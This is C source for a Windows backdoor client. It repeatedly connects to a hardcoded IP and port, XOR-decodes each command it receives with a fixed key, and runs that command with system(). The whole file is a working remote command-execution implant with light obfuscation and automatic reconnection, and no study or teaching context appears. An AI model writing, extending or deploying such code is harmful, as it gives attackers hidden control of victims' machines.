#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <string.h>
#include "function.c"
#include <stdlib.h>


#define IP "10.100.6.209"
#define PORT 8080
#define MASK "12345678900987654321"

int main(int argc, char const* argv[])
{
    WSADATA wsaData;
    SOCKET client_fd;
    struct sockaddr_in serv_addr = {};
    char cmd[512] = {};
    
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup error: %d\n", WSAGetLastError());
        return 1;
    }



    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(PORT);

    // Convert IPv4 and IPv6 addresses from text to binary
    // form
    if (InetPtonA(AF_INET, IP, &serv_addr.sin_addr) != 1) {
        printf("Invalid IP address\n");
        closesocket(client_fd);
        WSACleanup();
        return 1;
    }

    for(;;){
        if ((client_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)) == INVALID_SOCKET) 
            continue;

            
        if (connect(client_fd, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == SOCKET_ERROR) {

            closesocket(client_fd);
            continue;
        }
            
        for(;;){
            memset(cmd, 0, sizeof(cmd));
            ssize_t bytes = recv(client_fd, cmd, sizeof(cmd)-1, 0);
            if(bytes > 0){
                xor_string(cmd, MASK, strlen(cmd));
                system(cmd);
            }
            else {
                closesocket(client_fd);
                WSACleanup();
                break;
            }
        }
    }
    
  
    
    return 0;
}